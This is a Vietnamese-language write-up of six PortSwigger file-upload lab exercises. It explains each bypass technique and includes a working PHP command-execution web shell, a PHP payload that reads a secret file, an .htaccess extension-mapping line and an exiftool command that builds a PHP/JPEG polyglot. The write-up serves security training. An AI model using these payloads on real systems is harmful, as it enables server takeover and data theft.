# File Upload Vulnerabilities

---

## 1. Remote Code Execution via Web Shell Upload

* **Lab URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-web-shell-upload

Khi chức năng tải tệp không kiểm tra/lọc tệp trước khi lưu vào hệ thống tệp phía máy chủ, có thể tải lên web shell PHP và thực thi lệnh để đọc `/home/carlos/secret`:

```php
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" autofocus id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd'] . ' 2>&1');
    }
?>
</pre>
</body>
</html>
```

Ví dụ lệnh kiểm tra:
```text
ls /
cat /home/carlos/secret
```

![image1](./images/image1.png)

![image2](./images/image2.png)

![image3](./images/image3.png)

![image4](./images/image4.png)

![image5](./images/image5.png)

![image6](./images/image6.png)

![image7](./images/image7.png)

![image8](./images/image8.png)

---

## 2. Web Shell Upload via Content-Type Restriction Bypass

* **Lab URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-content-type-restriction-bypass

**MIME type** mô tả kiểu nội dung dữ liệu (`text/html`, `image/jpeg`, `application/json`, `application/pdf`, ...). Trong request `multipart/form-data`, mỗi phần có thể mang `Content-Type` riêng. Khi máy chủ chỉ tin vào `Content-Type` của phần tệp mà không kiểm tra nội dung thực tế, có thể đổi sang `image/jpeg` để tải lên tệp PHP.

Web shell hoặc payload đọc tệp trực tiếp:
```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

![image9](./images/image9.png)

![image10](./images/image10.png)

![image11](./images/image11.png)

![image12](./images/image12.png)

![image13](./images/image13.png)

![image14](./images/image14.png)

![image15](./images/image15.png)

---

## 3. Web Shell Upload via Path Traversal

* **Lab URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-path-traversal

Khi thư mục lưu tệp bị chặn thực thi mã (ví dụ thư mục avatars) nhưng tên tệp cho phép path traversal (hoặc mã hóa URL như `..%2f` nếu bộ lọc chuỗi thô loại bỏ `../`), tệp có thể được lưu sang thư mục khác có quyền thực thi và truy cập trực tiếp qua URL.

![image16](./images/image16.png)

![image17](./images/image17.png)

![image18](./images/image18.png)

![image19](./images/image19.png)

![image20](./images/image20.png)

![image21](./images/image21.png)

![image22](./images/image22.png)

![image23](./images/image23.png)

---

## 4. Web Shell Upload via Extension Blacklist Bypass

* **Lab URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-extension-blacklist-bypass

**`.htaccess`** là tệp cấu hình cấp thư mục của Apache (hiệu lực ngay cho thư mục hiện tại và thư mục con mà không cần khởi động lại). Trên Apache, nếu cho phép tải lên `.htaccess` và không chặn phần mở rộng tùy chỉnh, có thể ánh xạ phần mở rộng mới sang trình thông dịch PHP:

```apache
AddType application/x-httpd-php .l33t
```

Sau đó tải tệp shell với phần mở rộng `.l33t` (ví dụ `webshell.l33t`) để thực thi mã trên máy chủ.

![image24](./images/image24.png)

![image25](./images/image25.png)

![image26](./images/image26.png)

![image27](./images/image27.png)

![image28](./images/image28.png)

![image29](./images/image29.png)

![image30](./images/image30.png)

![image31](./images/image31.png)

![image32](./images/image32.png)

![image33](./images/image33.png)

![image34](./images/image34.png)

![image35](./images/image35.png)

![image36](./images/image36.png)

![image37](./images/image37.png)

![image38](./images/image38.png)

---

## 5. Web Shell Upload via Obfuscated File Extension

* **Lab URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-obfuscated-file-extension

Nếu logic kiểm tra phần mở rộng khớp phần đuôi dạng `.jpg` nhưng tầng xử lý tệp/hệ thống lại cắt chuỗi tại null byte (`%00` trong URL encoding -> `\0`), phần tên tệp đứng trước null byte có thể được giữ làm tên tệp thực tế khi lưu.

![image39](./images/image39.png)

![image40](./images/image40.png)

![image41](./images/image41.png)

![image42](./images/image42.png)

![image43](./images/image43.png)

![image44](./images/image44.png)

![image45](./images/image45.png)

---

## 6. Remote Code Execution via Polyglot Web Shell Upload

* **Lab URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-polyglot-web-shell-upload

**Metadata** là dữ liệu mô tả thông tin của tệp (như EXIF, Comment trên ảnh JPEG/PNG/GIF, hoặc thông tin tác giả/thuộc tính trên tài liệu/media). Khi ứng dụng kiểm tra tệp có phải là ảnh hợp lệ hay không nhưng vẫn lưu/thực thi tệp theo phần mở rộng mã nguồn, có thể chèn payload PHP vào trường metadata (ví dụ `Comment` bằng ExifTool) để tạo tệp polyglot vừa hợp lệ về cấu trúc ảnh vừa chứa mã PHP:

```bash
exiftool -Comment="<?php echo 'START ' . file_get_contents('/home/carlos/secret') . ' END'; ?>" <YOUR-INPUT-IMAGE>.jpg -o polyglot.php
```

![image46](./images/image46.png)

![image47](./images/image47.png)

![image48](./images/image48.png)

![image49](./images/image49.png)

![image50](./images/image50.png)

![image51](./images/image51.png)

![image52](./images/image52.png)

![image53](./images/image53.png)

![image54](./images/image54.png)

![image55](./images/image55.png)

![image56](./images/image56.png)

![image57](./images/image57.png)

![image58](./images/image58.png)
